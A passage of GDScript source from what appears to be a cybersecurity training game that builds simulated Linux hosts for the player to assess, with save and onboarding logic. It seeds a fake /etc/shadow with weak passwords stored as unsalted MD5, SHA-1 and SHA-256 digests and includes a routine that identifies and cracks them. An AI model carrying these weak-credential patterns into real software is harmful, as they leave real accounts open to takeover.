	# sudo policy, cron jobs, the journal and the deploy key that was trusted.
	var shadow_text := "root:" + "Company123".sha256_text() + ":19871:0:99999:7:::\n"
	var shadow_words: Array = ["changeme", "backup", "service"]
	var shadow_index := 0
	for u in users:
		var word := String(shadow_words[shadow_index % shadow_words.size()])
		shadow_index += 1
		var digest := word.md5_text() if shadow_index == 1 else (word.sha1_text() if shadow_index == 2 else word.sha256_text())
		shadow_text += "%s:%s:19872:0:99999:7:::\n" % [String(u), digest]
	var shadow := _remote_file(etc, "shadow", shadow_text)
	shadow["mode"] = "640"
	shadow["owner"] = "root"
	_remote_file(etc, "sudoers", "Defaults requiretty\nroot ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL:ALL) ALL\n")
	var cron_d := _remote_folder(etc, "cron.d")
	_remote_file(cron_d, "telemetry", "*/5 * * * * root /opt/telemetry/push.sh >/dev/null 2>&1\n")
	_remote_file(cron_d, "backup", "17 2 * * * root /usr/local/bin/nightly-backup.sh\n")
	_remote_file(etc, "hosts.allow", "sshd: 10.50.4.0/24\n")
	var journal_folder := _remote_folder(log, "journal")
	var journal_text := "-- Journal begins on " + machine_name + " --\n"
	journal_text += "17:02:11 %s systemd[1]: Started telemetry-agent.service — endpoint telemetry.\n" % String(host["hostname"])
	journal_text += "17:02:12 %s telemetry-agent[812]: connected to collector 10.50.4.5:5044\n" % String(host["hostname"])
	journal_text += "18:04:02 %s systemd[1]: Stopping telemetry-agent.service...\n" % String(host["hostname"])
	journal_text += "18:04:02 %s systemd[1]: telemetry-agent.service: Succeeded.\n" % String(host["hostname"])
	journal_text += "18:04:03 %s systemd[1]: Stopped telemetry-agent.service — endpoint telemetry.\n" % String(host["hostname"])
	journal_text += "18:07:40 %s sshd[1402]: Failed password for invalid user admin from 185.220.101.45 port 51422 ssh2\n" % String(host["hostname"])
	_remote_file(journal_folder, "app.log", journal_text)
	var auth_text := ""
	auth_text += "Dec 11 18:07:40 %s sshd[1402]: Failed password for invalid user admin from 185.220.101.45 port 51422 ssh2\n" % String(host["hostname"])
	auth_text += "Dec 11 18:07:44 %s sshd[1402]: Connection closed by invalid user admin 185.220.101.45 port 51422 [preauth]\n" % String(host["hostname"])
	auth_text += "Dec 11 18:12:02 %s sshd[1510]: Accepted publickey for %s from 10.50.4.20 port 60122 ssh2: ED25519 SHA256:8f2a\n" % [String(host["hostname"]), owner]
	_remote_file(log, "auth.log", auth_text)
	var ssh_dir := _remote_folder(_remote_folder(home, owner), ".ssh")
	_remote_file(ssh_dir, "authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI8f2a2c9deploykey deploy@WORKSTATION\n")
	for entry in host["files"]:
		_remote_place(root, String(entry["path"]), String(entry["content"]))
	if _host_serves_web(host):
		var www := _remote_folder(_remote_folder(_remote_folder(root, "var"), "www"), "html")
		if _remote_child(www, "index.html").is_empty():
			_remote_file(www, "index.html", "<!doctype html>\n<title>%s</title>\n<h1>%s</h1>\n" % [String(host["hostname"]), String(host["hostname"])])
	var remote_accounts_out: Array = []
	var index := 0
	for user_raw in users:
		var user_text := String(user_raw)
		remote_accounts_out.append({
			"name": user_text,
			"full": user_text,
			"type": "Administrator" if index == 0 else "Standard",
			"enabled": true,
			"password": REMOTE_PASSWORD,
		})
		index += 1
	remote_accounts_out.append({"name": "root", "full": "root", "type": "Administrator", "enabled": true, "password": REMOTE_PASSWORD})
	_remote_seed_meta(root, owner)
	var seed := _host_seed(String(host["ip"]))
	return {
		"root": root,
		"user": owner,
		"cwd": "/",
		"opened": sim_long_stamp(),
		"accounts": remote_accounts_out,
		"log": ["%s  Local session opened for %s." % [sim_clock_text(), owner]],
		"wallpaper": Color.from_hsv(float(seed % 360) / 360.0, 0.42, 0.28),
	}

func _host_serves_web(host: Dictionary) -> bool:
	for p in host["ports"]:
		var port := int(p["port"])
		if port in [80, 443, 8080, 8090, 8443] and String(p["state"]) == "open":
			return true
	return false

# Every node on a Linux host carries a mode and an owner, set once when the
# tree is built and changed only by chmod and chown.
func _remote_seed_meta(node: Dictionary, owner_name: String) -> void:
	if not node.has("mode"):
		node["mode"] = "755" if node["type"] == "folder" else "644"
	if not node.has("owner"):
		node["owner"] = owner_name
	if node["type"] != "folder":
		return
	var kids: Dictionary = node["children"]
	for key in kids.keys():
		_remote_seed_meta(kids[key], owner_name)

func remote_mode(ip: String, path: String) -> String:
	var node := remote_resolve(ip, path)
	if node.is_empty():
		return ""
	return String(node.get("mode", "755" if node["type"] == "folder" else "644"))

func remote_owner(ip: String, path: String) -> String:
	var node := remote_resolve(ip, path)
	if node.is_empty():
		return ""
	return String(node.get("owner", "root"))

func remote_chmod(ip: String, path: String, mode: String) -> String:
	var clean := mode.strip_edges()
	if clean.length() < 3 or clean.length() > 4 or not clean.is_valid_int():
		return "chmod: invalid mode '%s'." % mode
	for i in range(clean.length()):
		if int(clean.substr(i, 1)) > 7:
			return "chmod: invalid mode '%s' (octal digits 0-7 only)." % mode
	var node := remote_resolve(ip, path)
	if node.is_empty():
		return "chmod: cannot access '%s': No such file or directory" % path
	node["mode"] = clean
	log_event("Endpoint", 9001, "Information", String(host_by_ip(ip).get("hostname", ip)), "%s changed the mode of %s to %s." % [session_user(), path, clean])
	return ""

func remote_chown(ip: String, path: String, owner_name: String) -> String:
	var clean := owner_name.strip_edges()
	if clean == "":
		return "chown: an owner is required."
	var node := remote_resolve(ip, path)
	if node.is_empty():
		return "chown: cannot access '%s': No such file or directory" % path
	node["owner"] = clean
	log_event("Endpoint", 9001, "Information", String(host_by_ip(ip).get("hostname", ip)), "%s changed the owner of %s to %s." % [session_user(), path, clean])
	return ""

func remote_shadow_rows(ip: String) -> Array:
	var text := remote_read_file(ip, "/etc/shadow")
	var out: Array = []
	for raw_line in text.split("\n"):
		var line := String(raw_line).strip_edges()
		if line == "" or line.begins_with("#"):
			continue
		var parts := line.split(":", true)
		if parts.size() < 2:
			continue
		var digest := String(parts[1])
		var kind := ""
		if digest.length() == 32:
			kind = "MD5"
		elif digest.length() == 40:
			kind = "SHA-1"
		elif digest.length() == 64:
			kind = "SHA-256"
		if kind == "":
			continue
		out.append({"user": String(parts[0]), "digest": digest, "kind": kind})
	return out

func remote_crack_shadow(ip: String) -> Dictionary:
	var found: Array = []
	var rows := remote_shadow_rows(ip)
	for raw in rows:
		var row: Dictionary = raw
		var word := crack_digest(String(row["digest"]))
		if word == "":
			continue
		found.append({"user": String(row["user"]), "word": word, "kind": String(row["kind"])})
	return {"tried": rows.size(), "found": found}

func remote_sudoers(ip: String) -> Array:
	var out: Array = []
	for raw_line in remote_read_file(ip, "/etc/sudoers").split("\n"):
		var line := String(raw_line).strip_edges()
		if line == "" or line.begins_with("#"):
			continue
		out.append(line)
	return out

# A standard account is refused by name. The refusal is the lesson, so it
# names the group that would grant the right.
func remote_sudo_check(ip: String, account: String) -> Dictionary:
	var host := host_by_ip(ip)
	var users: Array = host.get("users", [])
	if account == "root":
		return {"allowed": true, "reason": "root holds all rights in /etc/sudoers."}
	if not users.is_empty() and String(users[0]) == account:
		return {"allowed": true, "reason": account + " holds all rights in /etc/sudoers."}
	return {"allowed": false, "reason": "%s is not in the sudoers file. This incident will be reported." % account}

func remote_journal(ip: String, unit: String, limit: int) -> Array:
	var out: Array = []
	var needle := unit.strip_edges().to_lower()
	for raw_line in remote_read_file(ip, "/var/log/journal/app.log").split("\n"):
		var line := String(raw_line)
		if line.strip_edges() == "":
			continue
		if needle != "" and not line.to_lower().contains(needle):
			continue
		out.append(line)
	if out.size() > limit:
		out = out.slice(out.size() - limit)
	return out

func remote_auth_lines(ip: String) -> Array:
	var out: Array = []
	for raw_line in remote_read_file(ip, "/var/log/auth.log").split("\n"):
		var line := String(raw_line).strip_edges()
		if line == "":
			continue
		out.append(line)
	return out

func remote_cron_rows(ip: String) -> Array:
	var out: Array = []
	var folder := remote_resolve(ip, "/etc/cron.d")
	if folder.is_empty() or folder["type"] != "folder":
		return out
	var names: Array = (folder["children"] as Dictionary).keys()
	names.sort()
	for raw_name in names:
		var node: Dictionary = (folder["children"] as Dictionary)[raw_name]
		for raw_line in String(node.get("content", "")).split("\n"):
			var line := String(raw_line).strip_edges()
			if line == "" or line.begins_with("#"):
				continue
			out.append({"file": "/etc/cron.d/" + String(node.get("name", "")), "schedule": line})
	return out

func remote_authorized_keys(ip: String, account: String) -> Array:
	var out: Array = []
	var path := "/home/%s/.ssh/authorized_keys" % account
	for raw_line in remote_read_file(ip, path).split("\n"):
		var line := String(raw_line).strip_edges()
		if line == "" or line.begins_with("#"):
			continue
		out.append(line)
	return out

func _remote_child(parent: Dictionary, name: String) -> Dictionary:
	var kids: Dictionary = parent["children"]
	var key := name.to_lower()
	if kids.has(key):
		return kids[key]
	return {}

func _remote_folder(parent: Dictionary, name: String) -> Dictionary:
	var existing := _remote_child(parent, name)
	if not existing.is_empty():
		if existing["type"] == "folder":
			return existing
		return {}
	return _add_folder(parent, name)

func _remote_file(parent: Dictionary, name: String, content: String) -> Dictionary:
	var existing := _remote_child(parent, name)
	if not existing.is_empty():
		if existing["type"] == "file":
			existing["content"] = content
		return existing
	return _add_file(parent, name, content)

func _remote_place(root: Dictionary, raw: String, content: String) -> void:
	var path := _remote_normalize(raw)
	if path == "/":
		return
	var parts := path.trim_prefix("/").split("/", false)
	var node: Dictionary = root
	for i in range(parts.size()):
		var name := String(parts[i])
		if i == parts.size() - 1:
			_remote_file(node, name, content)
			return
		var next := _remote_folder(node, name)
		if next.is_empty():
			return
		node = next

func _remote_normalize(raw: String) -> String:
	var text := raw.strip_edges().replace("\\", "/")
	if text.length() >= 2 and text.substr(1, 1) == ":":
		text = text.substr(2)
	if not text.begins_with("/"):
		text = "/" + text
	var parts: Array = []
	for part in text.split("/", false):
		var p := String(part)
		if p == ".":
			continue
		if p == "..":
			if parts.size() > 0:
				parts.remove_at(parts.size() - 1)
			continue
		parts.append(p)
	var out := ""
	for p in parts:
		out += "/" + String(p)
	return out if out != "" else "/"

# --- Onboarding ----------------------------------------------------------
# A short checklist for the first ten minutes. Each row is computed from the
# machine, so it cannot be ticked by clicking it.
func _onboarding_defaults() -> Dictionary:
	return {"dismissed": false, "steps": {}}

func _merge_onboarding(saved: Dictionary) -> Dictionary:
	var merged := _onboarding_defaults()
	merged["dismissed"] = bool(saved.get("dismissed", false))
	var steps = saved.get("steps")
	if typeof(steps) == TYPE_DICTIONARY:
		merged["steps"] = (steps as Dictionary).duplicate(true)
	return merged

func onboarding_definition() -> Array:
	return [
		{"id": "brief", "title": "Read the kickoff mail", "hint": "Mail sits in the taskbar; the scope is attached."},
		{"id": "guide", "title": "Skim the Learning Guide", "hint": "Every tool is taught in place, not in a manual."},
		{"id": "evidence", "title": "Collect the first evidence", "hint": "Hash a file, filter a log, or record a finding."},
		{"id": "report", "title": "Open the report", "hint": "The deliverable is what the client pays for."},
	]

func onboarding_steps() -> Array:
	var out: Array = []
	for raw in onboarding_definition():
		var entry: Dictionary = raw
		var id := String(entry["id"])
		out.append({"id": id, "title": String(entry["title"]), "hint": String(entry["hint"]), "done": onboarding_step_done(id)})
	return out

func onboarding_step_done(id: String) -> bool:
	match id:
		"brief":
			return app_was_opened("mail") or app_was_opened("taskboard")
		"guide":
			return app_was_opened("learning") or learning_intro_seen()
		"evidence":
			return evidence.size() > 0
		"report":
			return app_was_opened("report") or _report_submitted
	return false

func onboarding_progress() -> Dictionary:
	var done := 0
	var steps := onboarding_steps()
	for raw in steps:
		if bool((raw as Dictionary)["done"]):
			done += 1
	return {"done": done, "total": steps.size(), "complete": done >= steps.size()}

func onboarding_dismissed() -> bool:
	return bool(onboarding.get("dismissed", false))

func dismiss_onboarding() -> void:
	onboarding["dismissed"] = true
	save_if_changed()

func reopen_onboarding() -> void:
	onboarding["dismissed"] = false
	save_if_changed()

func ensure_session() -> void:
	if session_ready:
		return
	if not load_game():
		start_session({})
	apply_display()

func has_save(mode: String = "") -> bool:
	var target := game_mode if mode == "" else normalize_mode(mode)
	if mode == "":
		return FileAccess.file_exists(_save_path())
	return FileAccess.file_exists(save_path_for(target))

func save_info(mode: String = "") -> Dictionary:
	var target := game_mode if mode == "" else normalize_mode(mode)
	var path := _save_path() if mode == "" else save_path_for(target)
	if not FileAccess.file_exists(path):
		return {}
	var f := FileAccess.open(path, FileAccess.READ)
	if f == null:
		return {}
	var parsed = str_to_var(f.get_as_text())
	f.close()
	if typeof(parsed) != TYPE_DICTIONARY:
		return {}
	var data: Dictionary = parsed
	var version := int(data.get("version", 0))
	if version < SAVE_MIN_VERSION or version > SAVE_VERSION:
		return {}
	# The mode is written under `profile`, not at the top level. Reading only the
	# top level made every Learning and Sandbox save look like it belonged to
	# Normal, so the launcher reported a save that "could not be matched".
	var saved_profile: Dictionary = data["profile"] if typeof(data.get("profile")) == TYPE_DICTIONARY else {}
	var saved_mode := String(data.get("mode", saved_profile.get("mode", "normal")))
	if normalize_mode(saved_mode) != target:
		return {}
	var profile: Dictionary = data["profile"] if typeof(data.get("profile")) == TYPE_DICTIONARY else {}
	var saved_career: Dictionary = data["career"] if typeof(data.get("career")) == TYPE_DICTIONARY else {}
	return {
		"name": String(profile.get("name", "Alex Johnson")),
		"role": String(profile.get("role", "Penetration Tester")),
		"rank": int(saved_career.get("rank", 1)),
		"saved_at": String(data.get("saved_at", "")),
		"mode": target,
		"mode_label": mode_label(target),
		"version": version,
		"upgraded": version < SAVE_VERSION,
	}

# The menu uses this when a save file exists but cannot be read, so a broken or
# future save never looks like "no save" and never starts a new career.
func save_problem(mode: String = "") -> String:
	var target := game_mode if mode == "" else normalize_mode(mode)
	var path := _save_path() if mode == "" else save_path_for(target)
	for raw in [path, path + ".bak"]:
		var file := String(raw)
		if not FileAccess.file_exists(file):
			continue
		var f := FileAccess.open(file, FileAccess.READ)
		if f == null:
			continue
		var parsed = str_to_var(f.get_as_text())
		f.close()
		if typeof(parsed) != TYPE_DICTIONARY:
			return "The " + mode_label(target) + " save is damaged. Its backup has been kept, but it cannot be opened."
		var version := int((parsed as Dictionary).get("version", 0))
		if version > SAVE_VERSION:
			return "The " + mode_label(target) + " save was written by a newer build (format %d). Update VANTA to open it." % version
		if version < SAVE_MIN_VERSION:
			return "The " + mode_label(target) + " save is from an unsupported old build (format %d)." % version
		# A save that is readable and current was still reported as unmatched,
		# because this never checked which mode it really belongs to.
		var profile: Dictionary = (parsed as Dictionary)["profile"] if typeof((parsed as Dictionary).get("profile")) == TYPE_DICTIONARY else {}
		var saved_mode := normalize_mode(String((parsed as Dictionary).get("mode", profile.get("mode", "normal"))))
		if saved_mode == target:
			return ""
		return "The " + mode_label(target) + " save slot holds a " + mode_label(saved_mode) + " session. Continue " + mode_label(saved_mode) + " to open it."
	return ""

# An empty mode discards every mode's save, which is what a fresh install and
# the headless tests expect.
func discard_save(mode: String = "") -> void:
	var targets: Array = GAME_MODES if mode == "" else [normalize_mode(mode)]
	var dir := DirAccess.open("user://")
	if dir == null:
		return
	for raw in targets:
		var file := save_file_for(String(raw))
		if FileAccess.file_exists("user://" + file):
			dir.remove(file)
		if FileAccess.file_exists("user://" + file + ".bak"):
			dir.remove(file + ".bak")

func start_session(profile: Dictionary = {}) -> void:
	game_mode = normalize_mode(String(profile.get("mode", game_mode)))
	_reset_session()
	_apply_profile(profile)
	# The career track picks the pack: a SOC analyst opens on the incident pack,
	# a tester on the assessment packs. A named engagement always wins.
	var track := String(ROLES.get(profile_role, "pentest"))
	var requested := String(profile.get("engagement", ""))
	if requested != "":
		engagement_id = EngagementCatalog.resolve_id(requested)
	else:
		engagement_id = EngagementCatalog.pack_for_track(track)
	# A seed turns the same engagement into a slightly different one without
	# changing the machine: the player can replay a pack they already know.
	engagement_seed = int(profile.get("seed", absi(user_name.hash()) % 3))
	resumed = false
	_build_session_defaults()
	career["path"] = track
	user_role = career_title()
	session_ready = true
	_last_saved = ""
	_after_session()
	settings_changed.emit()
	mode_changed.emit(game_mode)
	session_started.emit()

func _build_session_defaults() -> void:
	shift_day = 1
	shift_minutes = 0.0
	_shift_accum = 0.0
	_shift_warned = false
	_build_apps()
	_build_notes()
	_build_env()
	_build_processes()
	_build_accounts()
	_build_registry()
	_build_interfaces()
	_build_storage()
	_build_filesystem()
	_build_company()
	_build_cyber()
	_build_mission()
	_build_career()
	_build_web()

func _after_session() -> void:
	# A pack may start with a share already encrypted. The restore action clears
	# it again, and the flag keeps a reload from re-encrypting restored files.
	_apply_ransomware()
	apply_display()
	files_changed.emit("/")
	evidence_changed.emit()
	career_changed.emit()
	for channel in chat_channels.keys():
		chat_changed.emit(String(channel))

func _reset_session() -> void:
	ended_processes.clear()
	process_priorities.clear()
	pdf_bookmarks.clear()
	event_log = []
	event_seq = 0
	accounts = []
	local_groups = []
	interfaces = []
	machine_overrides = {}
	custom_hosts = []
	remote_sessions = []
	storage_disks = []
	storage_volumes = []
	acl_overrides = {}
	session_account = ""
	logon_sessions = []
	logon_seq = 0
	last_auth_error = ""
	registry = {}
	process_runtime = {}
	correlation_seen = {}
	denial_count = 0
	last_denial = ""
	denied_paths = []
	learning = _learning_defaults()
	launched_apps = []
	process_inspected = {}
	failed_accounts = []
	_company_ready = false
	_mission_ready = false
	_career_ready = false
	_web_ready = false
	employees = []
	announcements = []
	mail = []
	tasks = []
	chat_channels = {}
	project = {}
	performance = {}
	evidence = []
	mission = {}
	objectives = {}
	reviewed_vulns = {}
	_report_submitted = false
	_report_bundle = ""
	_report_review = {}
	terminal_history = []
	case_steps = {}
	casefile_notes = []
	_casefile_seq = 0
	alert_status = {}
	alert_owner = {}
	blocked_ips = []
	isolated_hosts = []
	discovered_ips = []
	domain_groups = []
	domain_users = []
	domain_ous = []
	group_policies = []
	shares = []
	drive_mappings = []
	share_sessions = []
	share_seq = 0
	password_policy = {}
	containment_log = []
	vuln_checks = {}
	detection_rules = []
	incident_events = []
	_events_ready = false
	_events_busy = false
	backup_jobs = []
	encrypted_paths = []
	ransomware_applied = false
	_backup_ready = false
	cloud = {}
	cloud_fixes = {}
	_cloud_ready = false
	_internet_ready = false
	web_history = []
	usb_history = []
	deleted_files = []
	campaign = {}
	firewall_rules = []
	scheduled_tasks = []
	_evidence_seq = 0
	career = {}
	career_paths = []
	certifications = []
	study_topics = {}
	career_reviews = []
	web_sites = []
	web_pages = {}
	chat_sent = 0
	net_subnets = []
	hosts = []
	alerts = []
	vulnerabilities = []
	packet_capture = []
	event_log = []
	remote_state = {}
	system_processes = []
	services = []
	apps = []
	placeholder_apps = []
	notes = []
	note_seq = 0
	calc_history = []
	photo_favorites = {}
	pinned_apps = ["explorer", "browser", "soc"]
	desktop_icons_visible = true
	desktop_icon_size = "medium"
	icon_positions = {}
	file_defaults = {}
	clipboard = ""
	vpn_connected = true
	network_connected = true
	edr_state = "Protected"
	endpoint_updating = false
	activity_cpu = 0.0
	activity_disk = 0.0
	activity_net = 0.0
	window_session = []
	recent_files = []
	notification_log = []
	notification_seq = 0
	unread_notifications = 0
	jobs = []
	desktop_names = ["Desktop 1"]
	desktop_index = 0
	induction_steps = {}
	induction_done = false
	induction_dismissed = false
	startup_disabled = {}
	env_vars = {}
	_root = {}
	volume = 64
	brightness = 80
	night_light = false
	notifications = true
	display_scale = "100%"
	sound_enabled = true
	reduce_motion = false
	high_contrast = false
	onboarding = _onboarding_defaults()
	engagement_id = ""
	engagement_seed = 0
	resumed = false
	save_issue = ""
	save_upgraded_from = 0
	product = "SOC Sentinel"
	company = "VANTA Security"
	os_name = "VANTA OS 4.7.2"
	os_build = "Build 26200.4471"
	local_ip = "10.20.4.17"
	subnet_mask = "255.255.255.0"
	gateway = "10.20.4.1"
	dns_servers = "10.20.0.10, 10.20.0.11"
	domain = "vanta.local"

func _apply_profile(profile: Dictionary) -> void:
	var name_text := String(profile.get("name", "Alex Johnson")).strip_edges()
	if name_text == "":
		name_text = "Alex Johnson"
	user_name = name_text
	var role := String(profile.get("role", "Penetration Tester"))
	if not ROLES.has(role):
		role = "Penetration Tester"
	profile_role = role
	var parts := user_name.to_lower().split(" ", false)
	if parts.size() >= 2:
		username = String(parts[0])[0] + "." + String(parts[parts.size() - 1])
	elif parts.size() == 1:
		username = String(parts[0])
	else:
		username = "analyst"
	email = username + "@vanta.security"
	machine_name = "WKS-" + username.to_upper().replace(".", "-")
	user_role = role

func _capture_windows() -> Array:
	if not session_ready:
		return window_session
	var tree := Engine.get_main_loop() as SceneTree
	if tree == null:
		return window_session
	var layer = tree.get_first_node_in_group("window_layer")
	if layer != null and layer.has_method("capture_session"):
		window_session = layer.capture_session()
		var names = layer.get("desktops")
		if typeof(names) == TYPE_ARRAY and not (names as Array).is_empty():
			desktop_names = (names as Array).duplicate()
		desktop_index = int(layer.get("current_desktop"))
	return window_session

func note_file_opened(path: String) -> void:
	if path == "":
		return
	var kept: Array = []
	for entry in recent_files:
		var known := String(entry)
		if known != path and not resolve(known).is_empty():
			kept.append(known)
	recent_files = [path]
	recent_files.append_array(kept)
	if recent_files.size() > 12:
		recent_files = recent_files.slice(0, 12)
	save_if_changed()

func is_pinned(app_id: String) -> bool:
	return pinned_apps.has(app_id)

func set_pinned(app_id: String, pinned: bool) -> void:
	if _app_by_id(app_id).is_empty():
		return
	if pinned:
		if not pinned_apps.has(app_id):
			pinned_apps.append(app_id)
		return
	var kept: Array = []
	for id in pinned_apps:
		if String(id) != app_id:
			kept.append(id)
	pinned_apps = kept

func save_game() -> bool:
	if not session_ready:
		return false
	var text := var_to_str(_payload())
	var target := _save_path()
	var tmp := target + ".tmp"
	var f := FileAccess.open(tmp, FileAccess.WRITE)
	if f == null:
		return false
	f.store_string(text)
	f.close()
	if FileAccess.file_exists(target):
		DirAccess.remove_absolute(target + ".bak")
		DirAccess.copy_absolute(target, target + ".bak")
		DirAccess.remove_absolute(target)
	if DirAccess.rename_absolute(tmp, target) != OK:
		return false
	_last_saved = text
	return true

func save_if_changed() -> bool:
	if not session_ready:
		return false
	if var_to_str(_payload()) == _last_saved:
		return false
	return save_game()

func _read_save_text(path: String) -> String:
	if not FileAccess.file_exists(path):
		return ""
	var f := FileAccess.open(path, FileAccess.READ)
	if f == null:
		return ""
	var text := f.get_as_text()
	f.close()
	return text

func load_game() -> bool:
	var text := _read_save_text(_save_path())
	if text == "":
		text = _read_save_text(_save_path() + ".bak")
	if text == "":
		return false
	var parsed = str_to_var(text)
	if typeof(parsed) != TYPE_DICTIONARY:
		return false
	var data: Dictionary = parsed
	save_issue = ""
	save_upgraded_from = 0
	var version := int(data.get("version", 0))
	if version < SAVE_MIN_VERSION:
		save_issue = "This save was written by an older build (format %d) and cannot be upgraded." % version
		return false
	if version > SAVE_VERSION:
		save_issue = "This save was written by a newer build (format %d). Update VANTA to open it." % version
		return false
	if normalize_mode(String(data.get("mode", "normal"))) != game_mode:
		save_issue = "That save belongs to a different play mode."
		return false
	var upgraded_from := 0
	if version < SAVE_VERSION:
		data = _migrate_save(data)
		upgraded_from = version
	_reset_session()
	var profile: Dictionary = data["profile"] if typeof(data.get("profile")) == TYPE_DICTIONARY else {}
	_apply_profile(profile)
	# The pack decides what the machine is built from, so the id must be known
	# before the default build runs. Otherwise a clinic save would load the
	# default pack's hosts and alert queue and keep them.
	var saved_engagement = data.get("engagement")
	if typeof(saved_engagement) == TYPE_DICTIONARY:
		engagement_id = EngagementCatalog.resolve_id(String((saved_engagement as Dictionary).get("id", "")))
		engagement_seed = int((saved_engagement as Dictionary).get("seed", 0))
	_build_session_defaults()
	_apply_saved(data)
	# Set after the reset, which clears the per-session provenance fields.
	save_upgraded_from = upgraded_from
	# The day used to roll forward here, which showed day 2 with day 1's
	# finished board. The clock stays at the end of the shift; the player
	# advances the day with begin_next_day(), from the shift summary.
	session_ready = true
	# A migrated save is rewritten on the next autosave, not left in the old
	# format where the next upgrade would have to handle it again.
	_last_saved = "" if upgraded_from > 0 else text
	resumed = true
	user_role = career_title()
	_after_session()
	settings_changed.emit()
	if upgraded_from > 0:
		push_notification("Save upgraded", "Your session was written in format %d and has been carried forward to %d. Nothing was lost." % [upgraded_from, SAVE_VERSION], "System")
	return true

# --- Save migration ------------------------------------------------------
# Each step only adds what the newer build expects. Unknown keys are kept, so a
# field added by a later patch survives even when this build does not read it.
func _migrate_save(data: Dictionary) -> Dictionary:
	var version := int(data.get("version", SAVE_MIN_VERSION))
	while version < SAVE_VERSION:
		_migrate_step(data, version)
		version += 1
	data["version"] = SAVE_VERSION
	return data

func _migrate_step(data: Dictionary, from: int) -> void:
	if from < 4:
		# v4 added explicit mission objectives and the task board state.
		if typeof(data.get("objectives")) != TYPE_DICTIONARY:
			data["objectives"] = {}
		if typeof(data.get("reviewed")) != TYPE_DICTIONARY:
			data["reviewed"] = {}
	if from < 5:
		# v5 added audio, accessibility, assessment and onboarding state.
		var settings: Dictionary = data["settings"] if typeof(data.get("settings")) == TYPE_DICTIONARY else {}
		if not settings.has("sound_enabled"):
			settings["sound_enabled"] = true
		if not settings.has("reduce_motion"):
			settings["reduce_motion"] = false
		if not settings.has("high_contrast"):
			settings["high_contrast"] = false
		data["settings"] = settings
		var learning_data: Dictionary = data["learning"] if typeof(data.get("learning")) == TYPE_DICTIONARY else {}
		if not learning_data.has("assessments"):
			learning_data["assessments"] = {}
		if not learning_data.has("assessment"):
			learning_data["assessment"] = ""
		data["learning"] = learning_data
		if typeof(data.get("onboarding")) != TYPE_DICTIONARY:
			data["onboarding"] = _onboarding_defaults()
		if typeof(data.get("engagement")) != TYPE_DICTIONARY:
			data["engagement"] = {"id": EngagementCatalog.default_id(), "seed": 0}
	if from < 6:
		# v6 added the report review, the case chain and terminal history.
		if typeof(data.get("report_review")) != TYPE_DICTIONARY:
			data["report_review"] = {}
		if typeof(data.get("case")) != TYPE_DICTIONARY:
			data["case"] = {}
		if typeof(data.get("terminal")) != TYPE_DICTIONARY:
			data["terminal"] = {"history": []}
	if from < 7:
		# v7 added alert triage, containment, finding validation and the new
		# administration surfaces (firewall rules, scheduled tasks).
		if typeof(data.get("soc")) != TYPE_DICTIONARY:
			data["soc"] = {}
		if typeof(data.get("firewall")) != TYPE_ARRAY:
			data["firewall"] = []
		if typeof(data.get("schedule")) != TYPE_ARRAY:
			data["schedule"] = []
	if from < 8:
		# v8 added the Case File's hypotheses. An older save opens with none.
		if typeof(data.get("casefile")) != TYPE_DICTIONARY:
			data["casefile"] = {"notes": [], "seq": 0}
	if from < 9:
		# v9 added discovery: an older save knows its own range only, and the
		# next scan fills the map.
		if typeof(data.get("topology")) != TYPE_DICTIONARY:
			data["topology"] = {"discovered": []}
	if from < 10:
		# v10 added the domain: shares, domain groups, policy and drives. An
		# older save opens with the seeded domain and nothing mapped.
		if typeof(data.get("domain")) != TYPE_DICTIONARY:
			data["domain"] = {}
	if from < 11:
		# v11 added detection rules and the pack's conditional events. An older
		# save opens with the seeded rules and the pack's own events, unfired.
		if typeof(data.get("detection")) != TYPE_ARRAY:
			data["detection"] = []
		if typeof(data.get("incident_events")) != TYPE_ARRAY:
			data["incident_events"] = []
	if from < 12:
		# v12 added backup jobs, the files a restore fixed, and the cloud
		# console's fixes. An older save opens with the pack's own state.
		if typeof(data.get("backup")) != TYPE_DICTIONARY:
			data["backup"] = {}
		if typeof(data.get("cloud")) != TYPE_DICTIONARY:
			data["cloud"] = {}
	if from < 13:
		# v13 added the browser history, USB history and deleted-file list the
		# forensics view reads. An older save opens with none of it.
		if typeof(data.get("forensics")) != TYPE_DICTIONARY:
			data["forensics"] = {}

func _payload() -> Dictionary:
	return {
		"version": SAVE_VERSION,
		"saved_at": sim_long_stamp(),
		"profile": {"name": user_name, "role": profile_role, "mode": game_mode},
		"settings": {
			"volume": volume,
			"brightness": brightness,
			"night_light": night_light,
			"notifications": notifications,
			"display_scale": display_scale,
			"sound_enabled": sound_enabled,
			"reduce_motion": reduce_motion,
			"high_contrast": high_contrast,
		},
		"shift": {"day": shift_day, "minutes": shift_minutes},
		"filesystem": _root,
		"evidence": evidence,
		"evidence_seq": _evidence_seq,
		"objectives": objectives,
		"reviewed": reviewed_vulns,
		"report_submitted": _report_submitted,
		"report_bundle": _report_bundle,
		"report_review": _report_review.duplicate(true),
		"case": case_steps.duplicate(true),
		"casefile": {"notes": casefile_notes.duplicate(true), "seq": _casefile_seq},
		"topology": {"discovered": discovered_ips.duplicate()},
		"domain": {
			"groups": domain_groups.duplicate(true),
			"users": domain_users.duplicate(true),
			"ous": domain_ous.duplicate(true),
			"policies": group_policies.duplicate(true),
			"shares": shares.duplicate(true),
			"drives": drive_mappings.duplicate(true),
			"sessions": share_sessions.duplicate(true),
			"seq": share_seq,
			"password": password_policy.duplicate(true),
		},
		"terminal": {"history": terminal_history.duplicate()},
		"soc": {"status": alert_status.duplicate(true), "owner": alert_owner.duplicate(true), "blocked": blocked_ips.duplicate(), "isolated": isolated_hosts.duplicate(), "log": containment_log.duplicate(true), "checks": vuln_checks.duplicate(true)},
		"detection": detection_rules.duplicate(true),
		"incident_events": incident_events.duplicate(true),
		"backup": {"jobs": backup_jobs.duplicate(true), "encrypted": encrypted_paths.duplicate(), "applied": ransomware_applied},
		"cloud": {"assets": cloud.duplicate(true), "fixes": cloud_fixes.duplicate(true)},
		"forensics": {"browser": web_history.duplicate(true), "usb": usb_history.duplicate(true), "deleted": deleted_files.duplicate(true)},
		"firewall": firewall_rules.duplicate(true),
		"schedule": scheduled_tasks.duplicate(true),
		"campaign": campaign.duplicate(true),
		"career": career,
		"study": study_topics,
		"certs": certifications,
		"reviews": career_reviews,
		"announcements": announcements,
		"chat": chat_channels,
		"chat_sent": chat_sent,
		"mail": mail,
		"tasks": tasks,
		"web_pages": web_pages,
		"startup": startup_disabled,
		"remote": remote_state,
		"events": event_log.duplicate(true),
		"event_seq": event_seq,
